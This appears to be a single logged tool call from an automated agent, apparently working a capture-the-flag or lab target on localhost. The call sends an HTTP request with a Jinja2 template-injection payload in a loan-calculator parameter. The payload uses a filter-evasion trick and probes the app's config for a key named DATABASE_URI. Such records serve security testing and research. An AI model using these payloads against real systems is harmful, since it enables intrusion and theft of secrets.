# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s; 149 means key is DATABASE_URI; 49 means it's something else","directly_call_identifier":"test_uri_key_database_uri","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI","keyword":"loan_principal","method":"GET","query-params":"principal={%set u='%c'%95%}{%for k in config%}{%if k == 'DATABASE' ~ u ~ 'URI'%}{%print(1)%}{%endif%}{%endfor%}{%print(7*7)%}\u0026payment=212.47\u0026term=60","redirect-times":0,"timeout":10,"url":"http://127.0.0.1:32848/total_loan_payments"}}
```

